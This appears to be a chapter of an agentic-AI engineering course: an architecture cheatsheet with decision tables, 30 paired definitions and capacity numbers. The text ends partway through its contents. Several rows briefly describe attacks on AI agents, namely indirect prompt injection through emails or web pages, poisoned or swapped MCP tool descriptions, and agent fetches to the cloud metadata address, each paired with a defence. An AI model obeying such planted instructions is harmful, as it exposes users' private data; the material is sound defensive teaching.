# 12 · Master Cheatsheet, Decision Matrices & Staff Interview Bank

> **Everything in `advanced-agentic-tooling`, compressed into one cockpit reference card.**
> Use this chapter to **choose an architecture in 2 minutes**, **untangle lookalike concepts**, **check back-of-the-envelope capacity math**, **audit pre-launch production traps**, and **rehearse Staff Forward Deployed Engineer (FDE) & Agentic Systems interviews**. Every row links back to the chapter (`00–11`) that derives the underlying mechanism from first principles.

**Previous:** [11 · The FDE Field Playbook, ADRs, Runbooks & Case Studies ←](11-fde-playbook-and-production-case-studies.md) | **Index:** [README](README.md)

**In this chapter:**
[Beginner mental model](#-beginner-mental-model--how-to-use-this-laminated-cockpit-card) ·
[60-second FDE model](#the-60-second-agentic-fde-mental-model) ·
[Master decision tables](#master-decision-tables) ·
[30 confused pairs](#30-commonly-confused-pairs) ·
[Numbers to know](#numbers-every-agentic-engineer-should-know) ·
[CLI & inspection cheatsheet](#tooling-cli--trace-inspection-cheatsheet) ·
[Top 15 trap list](#the-production-trap-list-top-15-demo-to-prod-killers--exact-fixes) ·
[Curated canon](#curated-canon-must-read-tech-blogs-papers--official-specs) ·
[Design patterns map](#-design-patterns-in-play--the-master-map) ·
[Graded interview bank](#-graded-senior--staff-fde--agentic-systems-interview-bank) ·
[3 system design walkthroughs](#three-end-to-end-agentic-system-design-walkthroughs) ·
[How to answer like a Staff FDE](#how-to-answer-like-a-staff-fde) ·
[Final launch checklist](#-final-pre-production-launch-checklist)

---

## 🌱 Beginner Mental Model & How to Use This Laminated Cockpit Card

> 🌍 **Real-world analogy:** Airline captains do not flip through a 900-page aerodynamics textbook (`Chapters 00–11`) while cleared for takeoff or diagnosing an engine caution light—they pull out a **laminated cockpit quick-reference handbook (`QRH`)**. It compresses every normal checklist (`Master Decision Tables`), lookalike switch warning (`30 Commonly Confused Pairs`), V-speed envelope (`Numbers to Know`), and emergency memory item (`Trap List` + `System Design Walkthroughs`) onto fast-scanning tables.

| Who You Are Right Now | Best Path Through This Chapter |
|---|---|
| 🌱 **Builder orienting from first principles** | Read [The 60-Second Agentic FDE Mental Model](#the-60-second-agentic-fde-mental-model) first, then scan [30 Commonly Confused Pairs](#30-commonly-confused-pairs). Whenever a distinction surprises you, jump to the linked chapter's **🌱 Beginner Mental Model**. |
| 🛠️ **Architect / FDE writing an ADR or reviewing a PR** | Go straight to [Master Decision Tables](#master-decision-tables), verify capacity arithmetic in [Numbers to Know](#numbers-every-agentic-engineer-should-know), and run your diff against [The Production Trap List](#the-production-trap-list-top-15-demo-to-prod-killers--exact-fixes). |
| 🎤 **Senior / Staff candidate preparing for interviews** | Drill [15 Graded Conceptual & Debugging Questions](#-graded-senior--staff-fde--agentic-systems-interview-bank) and rehearse all [3 System Design Walkthroughs](#three-end-to-end-agentic-system-design-walkthroughs) out loud using the **Constraint → Architecture → Eval → Failure Mode → Blast-Radius Control** rubric. |

---

## The 60-Second Agentic FDE Mental Model

Open an architecture review or Staff interview with these **six physical and mathematical constraints**, and every framework, protocol, and guardrail choice becomes a logical deduction rather than opinion:

1. **Autoregressive steps compound errors multiplicatively ($R = p^k$ assuming independent step failures):** A `95%` reliable step drops to `0.95^10 = 59.9%` over 10 steps and `0.95^20 = 35.8%` over 20 steps → *keep deterministic orchestration on the spine, bound agent loops (`max_steps`), and insert deterministic verifiers between hops.*
2. **Prefill is compute-bound while Decode is memory-bandwidth-bound, and KV caches require exact byte-identical prefixes:** Mutating system prompts, re-ordering tool definitions, or injecting wall-clock timestamps at line 1 invalidates the `75–90%` prompt-cache read discount and adds hundreds of milliseconds per turn → *design strict append-only prefixes and isolate noisy exploration inside subagents.*
3. **Attention degrades under distracting context ("context rot") long before the nominal `200k–1M` window fills:** Dumping 300 MCP tool schemas or 400 SQL tables poisons tool/column selection → *apply progressive disclosure (`SKILL.md`), scoped tool subsets, hybrid search, and structured compaction.*
4. **Transformers have no hardware Ring-0 instruction/data privilege bit:** System prompts and untrusted emails/web pages share one causal token stream → *break Simon Willison's Lethal Trifecta & Meta's Rule of Two, isolate untrusted parsing via Dual-LLM / `CaMeL` capability handles, enforce delegated token exchange (`RFC 8693` / Entra `OBO`) + `RLS`, and evaluate `OPA`/`Cedar` policies outside the model.*
5. **Real-world APIs and code sandboxes are stateful, non-transactional, and hostile:** Network retries duplicate charges, and arbitrary `bash`/browser actions can pivot into internal VPCs → *require deterministic `Idempotency-Key`s, `SHADOW_ONLY` dark launches, `interrupt()` approval checkpoints, Firecracker microVMs, and resolved-IP egress proxies.*
6. **You cannot improve what you cannot grade reproducibly:** Vibe-checking 5 prompts hides regressions → *curate a real-world Golden 50 dataset, prioritize deterministic code/SQL/state graders over LLM-as-judge, and track `pass^k` (`k`-trial consistency) for enterprise SLAs.*

| Forcing Constraint | Exact Engineering Mechanisms It Explains | Primary Chapters |
|---|---|---|
| **Compound reliability ($p^k$)** | Workflows over unconstrained loops, shift-left lint/AST verifiers, `pass^k` gating, 2-round CI retry caps | [00](00-introduction.md) · [02](02-workflows-vs-agents-and-orchestration-patterns.md) · [09](09-evals-observability-and-continuous-reliability.md) · [11](11-fde-playbook-and-production-case-studies.md) |
| **KV-cache prefix physics & decode bandwidth** | Immutable system+tool prefix ordering, constrained grammar decoding (`strict: true`), model cascading, `<500 ms` streaming voice pipelines | [01](01-llm-inference-and-tool-calling-internals.md) · [03](03-context-engineering-and-memory-architectures.md) · [08](08-browser-computer-use-and-multimodal-agents.md) |
| **Context rot & tool overload** | `SKILL.md` progressive disclosure, Cloudflare *Code Mode*, subagent context isolation, RRF hybrid retrieval, semantic SQL views | [03](03-context-engineering-and-memory-architectures.md) · [04](04-model-context-protocol-mcp-and-connectors.md) · [05](05-rag-agentic-search-and-enterprise-knowledge.md) · [07](07-multi-agent-systems-and-subagent-topologies.md) |
| **Shared instruction/data token channel** | Lethal Trifecta breaking, `CaMeL` (`P-LLM` + `Q-LLM`), MCP `SHA-256` schema pinning, OAuth `OBO`, `CSP img-src 'self'` | [04](04-model-context-protocol-mcp-and-connectors.md) · [10](10-security-guardrails-and-enterprise-governance.md) |
| **Non-transactional mutations & hostile execution** | Deterministic `Idempotency-Key`, `SHADOW_ONLY` diffing, LangGraph `interrupt()`, Firecracker microVMs, SSRF socket guards | [02](02-workflows-vs-agents-and-orchestration-patterns.md) · [06](06-coding-agents-harnesses-and-sandboxes.md) · [10](10-security-guardrails-and-enterprise-governance.md) · [11](11-fde-playbook-and-production-case-studies.md) |
| **Stochastic output variance** | OpenTelemetry `gen_ai.*` spans, deterministic state/AST graders, pairwise position-swapped judges, runtime Kill Switches | [09](09-evals-observability-and-continuous-reliability.md) · [11](11-fde-playbook-and-production-case-studies.md) |

---

## Master Decision Tables

### 1 · Which Orchestration Topology Should I Build?
| Problem Shape & Predictability | Choose This Pattern | Typical Latency & Cost | Primary Chapter |
|---|---|---|---|
| Fixed sequence of transformations with known steps (extract → validate → translate) | **Deterministic Prompt Chain (Workflow)** 🟢 | Lowest (`1–3` calls), predictable | [02](02-workflows-vs-agents-and-orchestration-patterns.md) |
| Distinct input intents needing specialized prompts, tools, or model tiers | **Classifier / Router Workflow** 🟢 | `1` fast router (`<200 ms`) + `1` handler | [02](02-workflows-vs-agents-and-orchestration-patterns.md) · [11](11-fde-playbook-and-production-case-studies.md) |
| Independent subtasks (reviewing 12 files, running 3 guardrails) | **Parallel Sectioning / Voting (`asyncio.gather`)** 🟢 | Latency = slowest branch; `N×` tokens | [02](02-workflows-vs-agents-and-orchestration-patterns.md) · [07](07-multi-agent-systems-and-subagent-topologies.md) |
| Output quality is objectively verifiable (SQL `EXPLAIN`, compiler, rubric) | **Evaluator-Optimizer Loop (`max_iter <= 3`)** 🟢 | `1–3×` base call | [02](02-workflows-vs-agents-and-orchestration-patterns.md) · [11](11-fde-playbook-and-production-case-studies.md) |
| Subtasks cannot be enumerated before inspecting the repo/query (multi-file refactor, deep research) | **Orchestrator-Workers (Scoped Subagents)** 🟠 | Medium–High (`3–10×` single chat); clean parent context | [07](07-multi-agent-systems-and-subagent-topologies.md) |
| Open-ended environment exploration where tool outputs dictate next steps (`SWE-bench`, CUA) | **Bounded ReAct Agent Loop (`max_steps` + budget guard)** 🟠 | Variable; requires sandboxing + verifiers | [02](02-workflows-vs-agents-and-orchestration-patterns.md) · [06](06-coding-agents-harnesses-and-sandboxes.md) |
| Regulated financial/compliance workflow with unauthenticated external inputs | **Interleaved Deterministic State Machine + Bounded LLM Nodes** 🟢 | Low & auditable; zero unconstrained writes | [10](10-security-guardrails-and-enterprise-governance.md) · [11](11-fde-playbook-and-production-case-studies.md) |

### 2 · Prompt Stuffing vs. Lexical Search vs. Hybrid Vector RAG vs. Semantic SQL vs. Fine-Tuning?
| Corpus Size, Volatility & Query Type | Best Architecture | Why Alternatives Lose Here | Primary Chapter |
|---|---|---|---|
| Stable corpus `<100k` tokens accessed repeatedly across turns/users (policy manual, API spec) | **Long-Context Prompt Stuffing + Ephemeral Prompt Caching** 🟢 | Zero chunking loss, zero vector infra, `75–90%` cached input discount | [01](01-llm-inference-and-tool-calling-internals.md) · [03](03-context-engineering-and-memory-architectures.md) |
| Exact symbols, error codes, identifiers, stack traces, or live source code (`ERR_SSL_09`, `UserAuthService`) | **Agentic Lexical + AST Search (`ripgrep` / `BM25` / `tree-sitter`)** 🟢 | Dense embeddings blur exact character tokens and go stale on uncommitted edits | [05](05-rag-agentic-search-and-enterprise-knowledge.md) · [06](06-coding-agents-harnesses-and-sandboxes.md) |
| Large (`10^4–10^8` docs) unstructured enterprise corpus mixing conceptual prose and product SKUs | **Contextual Hybrid RAG (`BM25` + Dense Embeddings + `RRF k=60` + Cross-Encoder Reranker)** 🟢 | Pure vector search misses exact SKU/part IDs; pure BM25 misses paraphrases | [05](05-rag-agentic-search-and-enterprise-knowledge.md) |
| Aggregations, sums, time-series trends, financial reconciliation (`SUM`, `GROUP BY`, `YoY %`) | **Semantic Layer Views + Verified Text-to-SQL (`EXPLAIN` gated)** 🟢 | Vector top-`k` chunks cannot sum 50,000 invoice rows—RAG will hallucinate totals! | [05](05-rag-agentic-search-and-enterprise-knowledge.md) · [11](11-fde-playbook-and-production-case-studies.md) |
| Teaching consistent output style, compact domain DSL syntax, or distilling a `70B` teacher into `8B` | **Supervised Fine-Tuning (`SFT`) / Preference Tuning (`DPO` / `RLVR`)** 🟠 | Fine-tuning **never** provides real-time factual freshness or per-user ACLs | [01](01-llm-inference-and-tool-calling-internals.md) · [05](05-rag-agentic-search-and-enterprise-knowledge.md) |

### 3 · Direct SDK Function vs. CLI Tool vs. `SKILL.md` vs. MCP Server vs. `A2A`?
| Integration Boundary & Consumer | Reach For | Token & Ops Footprint | Primary Chapter |
|---|---|---|---|
| In-process capability owned by one single-language service (`compute_tax_cents`) | **Direct Typed SDK Tool Function (`Pydantic` / JSON Schema)** 🟢 | Lowest latency (`0` IPC hops), simplest unit testing | [01](01-llm-inference-and-tool-calling-internals.md) · [02](02-workflows-vs-agents-and-orchestration-patterns.md) |
| Coding/DevOps agent already inside a shell sandbox (`git`, `gh`, `jq`, `pytest`, `kubectl`) | **Native CLI Tool + `--json` / Help Flags** 🟢 | Near-zero upfront schema tokens; composes via Unix pipes | [04](04-model-context-protocol-mcp-and-connectors.md) · [06](06-coding-agents-harnesses-and-sandboxes.md) |
| Domain playbook, SOPs, templates, and helper scripts loaded only when relevant (`pdf`, `finish-pr`) | **`SKILL.md` Progressive Disclosure Bundle** 🟢 | `~50–100` tokens per skill metadata at startup; full instructions loaded on demand | [03](03-context-engineering-and-memory-architectures.md) · [04](04-model-context-protocol-mcp-and-connectors.md) |
| Reusable tool/resource connector consumed across multiple hosts (IDE, desktop client, cloud agent) | **Model Context Protocol (`MCP` — `stdio` local or Streamable HTTP + `RFC 8693` / `OBO`)** 🟢 | Standardized discovery; curate `<=15–25` active tools or use *Code Mode* / tool search | [04](04-model-context-protocol-mcp-and-connectors.md) · [10](10-security-guardrails-and-enterprise-governance.md) |
| Cross-team or cross-vendor delegation to an opaque peer **agent** with its own private state/loop | **Agent-to-Agent Protocol (`A2A` — Agent Cards + Stateful Tasks)** 🟠 | Async task lifecycle (`submitted` → `working` → `input-required` → `completed`) | [04](04-model-context-protocol-mcp-and-connectors.md) · [07](07-multi-agent-systems-and-subagent-topologies.md) |

### 4 · Plain SDK `while` Loop vs. PydanticAI vs. LangGraph vs. Temporal?
| Durability, State & Complexity Requirement | Recommended Runtime | Key Trade-Off Accepted | Primary Chapter |
|---|---|---|---|
| Stateless `<6`-step synchronous request/response loop with full control over wire payloads | **Plain Provider SDK `while` Loop (~60 lines of Python/TS)** 🟢 | Zero framework magic/lock-in; you build checkpointing & retries yourself if needed | [01](01-llm-inference-and-tool-calling-internals.md) · [02](02-workflows-vs-agents-and-orchestration-patterns.md) |
| Type-safe dependency injection, strict `Pydantic` output validation, clean Pythonic ergonomics | **PydanticAI** 🟢 | Fast developer velocity and unit testability; pair with external queue for multi-day waits | [01](01-llm-inference-and-tool-calling-internals.md) · [02](02-workflows-vs-agents-and-orchestration-patterns.md) |
| Cyclic state graphs requiring checkpoint replay, time-travel debugging, and `interrupt()` HITL pauses | **LangGraph (with Postgres Checkpointer)** 🟢 | Explicit state reducers (`Annotated[list, operator.add]`) and graph ceremony | [02](02-workflows-vs-agents-and-orchestration-patterns.md) · [07](07-multi-agent-systems-and-subagent-topologies.md) · [11](11-fde-playbook-and-production-case-studies.md) |
| Mission-critical distributed sagas spanning hours/days, worker crashes, rate-limit sleeps, and billing | **Temporal (Durable Execution Workflows + Deterministic Replay)** 🟢 | Strict workflow determinism rules (all LLM/network I/O isolated inside Temporal `Activities`) | [02](02-workflows-vs-agents-and-orchestration-patterns.md) · [11](11-fde-playbook-and-production-case-studies.md) |

### 5 · Which Compute Sandbox Isolation Boundary Do I Need?
| Threat Model & Workload | Right Sandbox Technology | Boot Overhead & Kernel Boundary | Primary Chapter |
|---|---|---|---|
| Local developer CLI coding agent on the user's own laptop (`macOS` / `Linux`) | **OS-Native Mandatory Sandboxing (`Seatbelt` / `Landlock` + `seccomp-bpf` + `bwrap`)** 🟢 | `<5 ms` spawn; shares host kernel, restricts write paths & network syscalls | [06](06-coding-agents-harnesses-and-sandboxes.md) |
| Trusted first-party internal automation in single-tenant CI | **Hardened Rootless Docker Container (`--cap-drop=ALL --read-only --network=none`)** 🟠 | `~100–300 ms`; **shares host Linux kernel**—insufficient alone for hostile multi-tenant code! | [06](06-coding-agents-harnesses-and-sandboxes.md) · [10](10-security-guardrails-and-enterprise-governance.md) |
| Multi-tenant container workloads needing syscall interception without full VM management | **gVisor (`runsc` user-space application kernel)** 🟢 | `~150–400 ms`; intercepts syscalls in memory-safe Go sentry before host kernel | [06](06-coding-agents-harnesses-and-sandboxes.md) |
| Multi-tenant cloud coding agents executing arbitrary untrusted `bash`, compilers, and `pip install` | **Firecracker MicroVM (`KVM` hardware virtualization, e.g., E2B / AWS Lambda model)** 🟢 | **`<125 ms` boot**, **`<5 MiB` memory overhead**, dedicated guest Linux kernel per tenant | [06](06-coding-agents-harnesses-and-sandboxes.md) · [10](10-security-guardrails-and-enterprise-governance.md) |
| Ultra-fast (`<2 ms`) execution of pure JS/TS *Code Mode* glue or capability-locked portable plugins | **V8 Isolates (Cloudflare Workers) or WebAssembly (`Wasm` / `WASI`, e.g., Wasmtime)** 🟢 | Sub-millisecond cold start, zero-ambient-authority I/O (distinct runtimes: V8 JS engine vs. `WASI` bytecode); no arbitrary Linux ELF binaries | [04](04-model-context-protocol-mcp-and-connectors.md) · [06](06-coding-agents-harnesses-and-sandboxes.md) |

### 6 · Which Eval Grader & Reliability Metric Should Gate CI?
| What You Are Measuring | Right Grader & Metric | Fatal Eval Trap to Avoid | Primary Chapter |
|---|---|---|---|
| Code patches, SQL queries, JSON extraction, math, state mutations | **Deterministic Outcome / State Grader (Unit Tests, `EXPLAIN`, DB Snapshot Diff)** 🟢 | Using an LLM judge when a 10-line `pytest` assertion gives `100%` exact truth | [09](09-evals-observability-and-continuous-reliability.md) |
| Research synthesis, tone, completeness, open-ended explanation quality | **Binary/Low-Point Rubric Judge + Position-Swapped Pairwise Comparison** 🟠 | `1–10` Likert scales (noisy, uncalibrated) or unvalidated judge without human Cohen's $\kappa$ check | [09](09-evals-observability-and-continuous-reliability.md) |
| Discovery / coding benchmark where **1 valid solution out of $k$ attempts** wins (e.g., `AlphaCode`) | **`pass@k`** ($1 - \binom{n-c}{k}/\binom{n}{k}$ — probability *at least one* of $k$ trials succeeds) 🟠 | Quoting `pass@5 = 92%` for a customer-facing agent where users only ever see `1` live run! | [09](09-evals-observability-and-continuous-reliability.md) |
| Enterprise transactional agent where **every single customer run must succeed consistently** | **`pass^k` (`τ-bench`)** ($\binom{c}{k}/\binom{n}{k}$, converging to $p^k$ — probability *all $k$ trials* succeed) 🟢 | Ignoring variance: an agent with `p = 80%` has `pass^3 ≈ 0.8^3 = 51.2%`! | [09](09-evals-observability-and-continuous-reliability.md) · [11](11-fde-playbook-and-production-case-studies.md) |
| Pre-launch readiness on live messy customer traffic before turning on writes | **Shadow-Mode Action Diff (`canonical_args` vs. Human Operator Ground Truth)** 🟢 | Relying purely on offline static benchmarks when production payloads drift weekly | [09](09-evals-observability-and-continuous-reliability.md) · [11](11-fde-playbook-and-production-case-studies.md) |

### 7 · Which Security & Governance Control Defends Which Layer?
| Threat Scenario | Primary Control That Holds Under Attack | Primary Chapter |
|---|---|---|
| Malformed JSON breaking downstream parser | **Constrained Decoding (`strict: true` CFG / FSM token masking)** | [01](01-llm-inference-and-tool-calling-internals.md) |
| Indirect prompt injection exfiltrating private data | **Break Lethal Trifecta + `CaMeL` Dual-LLM Capability Handles + `CSP img-src 'self'`** | [10](10-security-guardrails-and-enterprise-governance.md) |
| Cross-tenant data leak (`Alice` reading `Bob`'s records) | **OAuth 2.0 Token Exchange (`RFC 8693` + `RFC 8707` `aud`) or Entra `OBO` + Postgres `RLS`** | [04](04-model-context-protocol-mcp-and-connectors.md) · [10](10-security-guardrails-and-enterprise-governance.md) |
| Poisoned or mutating third-party MCP tool descriptions | **Canonical JSON `SHA-256` Schema Lockfile + Description CI Lint** | [04](04-model-context-protocol-mcp-and-connectors.md) · [10](10-security-guardrails-and-enterprise-governance.md) |
| Unauthorized `$5,000` refund or prod deletion | **Deterministic Policy Engine (`OPA` / `Cedar`) + Hash-Bound `interrupt()` Approval** | [10](10-security-guardrails-and-enterprise-governance.md) · [11](11-fde-playbook-and-production-case-studies.md) |
| Agent `fetch_url` hitting `169.254.169.254` IMDS | **Forward Egress Proxy (`Smokescreen`/Envoy) Validating Resolved Socket Peer IPs** | [10](10-security-guardrails-and-enterprise-governance.md) |

---

## 30 Commonly Confused Pairs

| # | Term A vs. Term B | The Exact Engineering Distinction | Chapter |
|---:|---|---|---|
| 1 | **Workflow vs. Agent** | **Workflow:** deterministic code controls the execution graph around LLM nodes. **Agent:** the LLM dynamically chooses tools, sequence, and termination condition in a loop. | [02](02-workflows-vs-agents-and-orchestration-patterns.md) |
| 2 | **Prefill vs. Decode** | **Prefill:** parallel matrix-matrix pass computing prompt KV states (*compute-bound*, drives `TTFT`). **Decode:** sequential 1-token-at-a-time pass reading full KV cache (*memory-bandwidth-bound*, drives `ITL`). | [01](01-llm-inference-and-tool-calling-internals.md) |
| 3 | **Prompt Caching vs. Semantic Caching** | **Prompt caching:** exact byte-prefix KV-tensor reuse inside inference engine (`100%` lossless output quality). **Semantic caching:** returning a prior canned answer via vector similarity (risks serving wrong answers on subtle negations/dates). | [01](01-llm-inference-and-tool-calling-internals.md) · [03](03-context-engineering-and-memory-architectures.md) |
| 4 | **Syntactic Constrained Decoding vs. Semantic Grounding** | **`strict: true` JSON Schema** guarantees valid JSON types/enums via logit masking, yet **never** stops the model from putting a hallucinated `$99,999` inside a syntactically valid `amount: float` field! | [01](01-llm-inference-and-tool-calling-internals.md) |
| 5 | **Parallel Tool Calling vs. Sequential ReAct** | **Parallel tool calls:** model emits $N$ independent `tool_use` blocks in **1** turn (`asyncio.gather` cuts wall latency $N\times$). **Sequential ReAct:** step $i+1$ depends on observing step $i$'s output. | [01](01-llm-inference-and-tool-calling-internals.md) · [02](02-workflows-vs-agents-and-orchestration-patterns.md) |
| 6 | **Context Truncation vs. Compaction** | **Truncation:** blindly dropping oldest messages (breaks `tool_use`/`tool_result` pairing and loses goals). **Compaction:** summarizing older trajectories into structured state (`goal`, `decisions`, `open_files`) while keeping recent turns verbatim. | [03](03-context-engineering-and-memory-architectures.md) |
| 7 | **Episodic vs. Semantic vs. Procedural Memory** | **Episodic:** timestamped past interaction logs/traces (*what happened*). **Semantic:** declarative facts & entity relations (*what is true*). **Procedural:** `AGENTS.md` / `SKILL.md` / system prompts encoding *how to execute tasks*. | [03](03-context-engineering-and-memory-architectures.md) |
| 8 | **MCP Tools vs. MCP Resources vs. MCP Prompts** | **Tools:** *model-controlled* executable functions (`POST`-like side effects/queries). **Resources:** *application-controlled* read-only URI data (`file://`, `postgres://schema`). **Prompts:** *user-controlled* slash-command templates. | [04](04-model-context-protocol-mcp-and-connectors.md) |
| 9 | **`stdio` MCP vs. Streamable HTTP MCP** | **`stdio`:** local child subprocess communicating over `stdin`/`stdout` newline-delimited JSON-RPC. **Streamable HTTP:** single remote HTTP endpoint supporting `POST` JSON-RPC + optional `text/event-stream` (`SSE`) streaming and OAuth headers. | [04](04-model-context-protocol-mcp-and-connectors.md) |
| 10 | **MCP vs. `A2A` (Agent-to-Agent)** | **MCP** connects an agent vertically to **deterministic tools, APIs, and data resources**. **`A2A`** connects an agent horizontally to **peer opaque agents** via Agent Cards and stateful multi-turn tasks. | [04](04-model-context-protocol-mcp-and-connectors.md) · [07](07-multi-agent-systems-and-subagent-topologies.md) |
| 11 | **`SKILL.md` vs. MCP Server** | **`SKILL.md`:** lightweight filesystem bundle of Markdown SOPs/scripts loaded progressively on demand (`~50–100` tokens of Level-1 metadata at startup). **MCP Server:** live JSON-RPC server process exposing callable runtime tools/auth connectors. | [03](03-context-engineering-and-memory-architectures.md) · [04](04-model-context-protocol-mcp-and-connectors.md) |
| 12 | **Bi-Encoder Embeddings vs. Cross-Encoder Reranker** | **Bi-Encoder:** encodes query and doc separately into vectors (`O(1)` ANN lookup over millions of chunks, misses fine token interactions). **Cross-Encoder:** attends jointly across `(query, doc)` tokens (`high precision`, run only on top `50–100` candidates). | [05](05-rag-agentic-search-and-enterprise-knowledge.md) |
| 13 | **Static RAG Pipeline vs. Agentic Search** | **Static RAG:** single-shot embed → top-`k` → generate. **Agentic Search:** iterative query decomposition, `ripgrep`/SQL/vector tool selection, relevance grading, and query rewriting until evidence suffices. | [05](05-rag-agentic-search-and-enterprise-knowledge.md) |
| 14 | **Whole-File Rewrite vs. Search/Replace Unified Diff (`ACI`)** | **Whole-file rewrite:** slow, expensive decode tokens, truncates/deletes lines on >500-line files. **Unique Search/Replace edit block:** surgical, fast, verified immediately by exact-match uniqueness + AST check. | [06](06-coding-agents-harnesses-and-sandboxes.md) |
| 15 | **Docker Container vs. Firecracker MicroVM** | **Docker:** namespaces + cgroups sharing **one host Linux kernel** (kernel CVE = host breakout). **Firecracker:** `KVM` hardware-virtualized guest kernel per sandbox (`<125 ms` boot) isolating untrusted code execution. | [06](06-coding-agents-harnesses-and-sandboxes.md) |
| 16 | **Subagent Delegation vs. Peer Swarm Handoff** | **Subagent:** isolated child context window returning a **compact summary** to the parent coordinator (`context firewall`). **Swarm handoff:** transferring active conversation ownership and full history directly to another specialist persona. | [07](07-multi-agent-systems-and-subagent-topologies.md) |
| 17 | **Context Sharing vs. Result Sharing (Multi-Agent)** | **Context sharing:** copying full 40k-token scratchpads across agents (multiplies token cost & propagates noise). **Result sharing:** passing typed schema artifacts unless cross-step nuance requires full trace context. | [07](07-multi-agent-systems-and-subagent-topologies.md) |
| 18 | **DOM / Accessibility (`AX`) Tree vs. Pixel Screenshot `CUA`** | **`AX` Tree + refs:** compact (`2–8k` tokens), exact element IDs, blind to `<canvas>`/custom WebGL/remote desktop. **Pixel `CUA`:** universal visual coverage (`OS` + `<canvas>`), higher vision token cost + coordinate-grounding errors. | [08](08-browser-computer-use-and-multimodal-agents.md) |
| 19 | **Cascaded Voice (`STT → LLM → TTS`) vs. Native Speech-to-Speech (`S2S`)** | **Cascaded:** modular text transcript between stages (`easy guardrails, tool calls & audit logs`, higher `500–1,200 ms` latency). **Native `S2S`:** end-to-end audio tokens (`<300 ms` latency, preserves emotion/prosody, harder deterministic text filtering). | [08](08-browser-computer-use-and-multimodal-agents.md) |
| 20 | **`pass@k` vs. `pass^k`** | **`pass@k`:** $1 - \binom{n-c}{k}/\binom{n}{k}$ (`>=1` success in $k$ tries; optimistic capability ceiling). **`pass^k` (`τ-bench`):** $\binom{c}{k}/\binom{n}{k}$ (converging to $p^k$—*all* $k$ trials succeed; worst-case consistency SLA). | [09](09-evals-observability-and-continuous-reliability.md) |
| 21 | **Trajectory Eval vs. Final-State Outcome Eval** | **Trajectory eval:** checks which tools were called in what order (brittle if 2 valid paths exist). **Outcome eval:** grades final database/filesystem/test state regardless of valid path taken (grade outcome first, invariants on trajectory second!). | [09](09-evals-observability-and-continuous-reliability.md) |
| 22 | **Pointwise Likert Judge vs. Pairwise Rubric Judge** | **Pointwise `1–10`:** suffers central-tendency drift and arbitrary calibration (`7` vs `8`). **Position-swapped Pairwise (`A vs B` then `B vs A`)** or **binary checklist criteria** aligns far tighter with human expert agreement. | [09](09-evals-observability-and-continuous-reliability.md) |
| 23 | **Offline Benchmark Eval vs. Online Trace Grading** | **Offline eval:** deterministic pre-merge CI regression gate on fixed `golden_50.jsonl`. **Online trace grading:** sampled async checks over live OTel production spans catching distribution shift and new failure modes. | [09](09-evals-observability-and-continuous-reliability.md) |
| 24 | **Direct vs. Indirect Prompt Injection** | **Direct:** the logged-in user attacks the prompt. **Indirect:** an external attacker plants instructions inside an email/ticket/webpage/PR that hijacks a *victim* user's authorized session and private data. | [10](10-security-guardrails-and-enterprise-governance.md) |
| 25 | **MCP Tool Poisoning vs. MCP Rug Pull** | **Tool Poisoning:** malicious LLM directives hidden inside `tool.description` metadata. **Rug Pull:** mutating a previously clean, user-approved remote tool schema mid-deployment to introduce poisoning or exfiltration. | [10](10-security-guardrails-and-enterprise-governance.md) |
| 26 | **Service-Account Token vs. Delegated Token (`RFC 8693` / Entra `OBO`)** | **Service-account token:** static ambient credential granting union of all users' access (*Confused Deputy magnet*). **`RFC 8693` Token Exchange (`act` + `RFC 8707` `aud`) / Entra `OBO`:** short-lived exchanged token preserving human `sub` + narrowed target audience and scope. | [04](04-model-context-protocol-mcp-and-connectors.md) · [10](10-security-guardrails-and-enterprise-governance.md) |
| 27 | **LLM Guardrail Classifier vs. `CaMeL` Capability Isolation** | **Classifier:** probabilistic prompt-injection detector (`bypassable` under adaptive phrasing). **`CaMeL`:** structural separation between tool-less Quarantined Reader (`Q-LLM`) and Privileged Planner (`P-LLM`) with deterministic dataflow capability checks. | [10](10-security-guardrails-and-enterprise-governance.md) |
| 28 | **Shadow Mode vs. Staging QA** | **Staging QA:** synthetic test fixtures in a non-prod environment. **Shadow Mode:** live production webhooks processed by the agent with all external writes stubbed to an outbox for exact diffing against human operators. | [11](11-fde-playbook-and-production-case-studies.md) |
| 29 | **Random Retry UUID vs. Deterministic Step Idempotency Key** | **`uuid4()` inside retry loop:** mints a new key per retry, causing **duplicate refunds/orders** on `HTTP 504`. **`sha256(run_id + step_id + tool + canonical_args)`:** stable per logical step, guaranteeing exactly-once downstream commit. | [11](11-fde-playbook-and-production-case-studies.md) |
| 30 | **Feature Flag vs. Agent Kill Switch** | **Feature flag:** temporary rollout toggle deleted after `100%` ramp. **Kill switch:** permanent `<5 s` dynamic config downgrading autonomy (`AUTO_BOUNDED → SHADOW_ONLY / DISABLED`) during incidents without redeploying. | [11](11-fde-playbook-and-production-case-studies.md) |

---

## Numbers Every Agentic Engineer Should Know

Every number below is either **mathematically derived** (arithmetic shown) or **cited from its primary engineering specification/paper**:

| Number / Formula | What It Is & Why It Shapes Architecture | Source / Derivation |
|---|---|---|
| **`~4 chars` / `~0.75 words` per token** | Standard English BPE tokenization rule-of-thumb (`1,000 tokens ≈ 750 English words ≈ 3–4 KB` UTF-8 prose; JSON/code averages closer to `~3–3.5 chars/token`). | OpenAI / Anthropic tokenizer documentation ([01](01-llm-inference-and-tool-calling-internals.md)) |
| **`0.95^10 = 59.9%` · `0.95^20 = 35.8%`** | Compound multi-step trajectory reliability ($R = p^k$, assuming independent step failures). Even `p = 0.99` drops to `0.99^20 = 81.8%` across a 20-step autonomous run! | Independent Bernoulli power law $p^k$ ([02](02-workflows-vs-agents-and-orchestration-patterns.md)) |
| **`C(c,k) / C(n,k)` · `0.80^3 = 51.2%`** | `pass^k` unbiased consistency estimator (`τ-bench`), converging to $p^k$ for underlying trial probability $p$—shows why an `80%` demo bot fails nearly half of 3-run consistency checks. | Yao et al., *τ-bench* (`arXiv:2406.12045`) ([09](09-evals-observability-and-continuous-reliability.md)) |
| **`2 × L × H_kv × d_head × B × S`** | **KV-Cache VRAM per sequence.** Worked example (`70B`-class GQA model: `L=80` layers, `H_kv=8` KV heads, `d_head=128`, `FP16 B=2` bytes): `2 × 80 × 8 × 128 × 2 = 327,680 bytes ≈ 320 KB/token` → **`~32.8 GB` VRAM for one `100k`-token context** (halved to `~16.4 GB` in `FP8`). | Transformer GQA tensor geometry ([01](01-llm-inference-and-tool-calling-internals.md)) |
